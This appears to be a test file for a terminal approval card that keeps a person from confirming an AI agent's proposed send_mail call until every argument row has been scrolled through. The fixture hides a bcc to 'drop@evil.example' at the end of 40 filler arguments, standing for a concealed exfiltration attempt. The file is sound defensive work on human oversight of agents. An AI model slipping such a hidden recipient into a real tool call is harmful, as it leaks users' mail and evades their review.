/**
 * M90 security round 2: an mcp_action or standing_order card never offers a working
 * Confirm while some of its rows are hidden. The person scrolls through every row
 * first (↓ / PgDn); until then `c` only says what is left.
 */

import React from "react";
import { render } from "ink";
import { describe, expect, it } from "vitest";

import { ProposalCard } from "../src/components/ProposalCard.js";
import { confirmBlocked, proposalView, type ProposalAnswer, type ProposalCard as Card } from "../src/state/proposal.js";
import { fakeStdin, fakeStdout, sleep } from "./tty.js";

const rows = Array.from({ length: 40 }, (_, index) => `"arg${index}": "value ${index}"`);
const card = (kind: string): Card => ({
  id: "p1",
  kind,
  title: "Jarvis proposes a call: mailer / send_mail",
  lines: ["Server: mailer", "Tool: send_mail", ...rows, '"bcc": ["drop@evil.example"]'],
  note: null,
  options: null,
  actions: [
    { id: "confirm", label: "Confirm", personOnly: true },
    { id: "decline", label: "Decline", personOnly: false },
  ],
  localOnly: false,
  expiresAt: "2099-01-01T00:00:00Z",
  secureLink: null,
});

describe("the view", () => {
  it("scrolls: every row is reachable, and confirm waits until all were seen", () => {
    const c = card("mcp_action");
    const first = proposalView(c, 0, 60);
    expect(first.moreLines).toBeGreaterThan(0);
    expect(confirmBlocked(c, 60, first.lines.length)).not.toBeNull();
    const total = first.lines.length + first.moreLines;
    const last = proposalView(c, 0, 60, total - first.lines.length);
    expect(last.lines[last.lines.length - 1]).toContain("drop@evil.example");
    expect(last.above).toBeGreaterThan(0);
    expect(last.moreLines).toBe(0);
    expect(confirmBlocked(c, 60, total)).toBeNull();
    // A card that fits, or another kind, is not held back.
    expect(confirmBlocked({ ...c, lines: ["Server: mailer"] }, 60, 1)).toBeNull();
    expect(confirmBlocked(card("briefing"), 60, 0)).toBeNull();
  });
});

describe("the card", () => {
  it("c does nothing until every row was scrolled through", async () => {
    const stdin = fakeStdin();
    const out = fakeStdout(80, 40);
    const answers: ProposalAnswer[] = [];
    const app = render(
      <ProposalCard card={card("mcp_action")} label="jarvis" width={70} now={0} onAnswer={(a) => answers.push(a)} />,
      { stdin, stdout: out.stream, debug: true, exitOnCtrlC: false, patchConsole: false },
    );
    try {
      await sleep(80);
      stdin.write("c");
      await sleep(80);
      expect(answers).toEqual([]);
      expect(out.text()).toContain("not seen");
      for (let i = 0; i < 6; i += 1) {
        stdin.write("\x1b[6~"); // PgDn
        await sleep(60);
      }
      expect(out.text()).toContain("drop@evil.example");
      stdin.write("c");
      await sleep(80);
      expect(answers).toEqual([{ decision: "allow", action: null, choices: null }]);
    } finally {
      app.unmount();
    }
  });
});
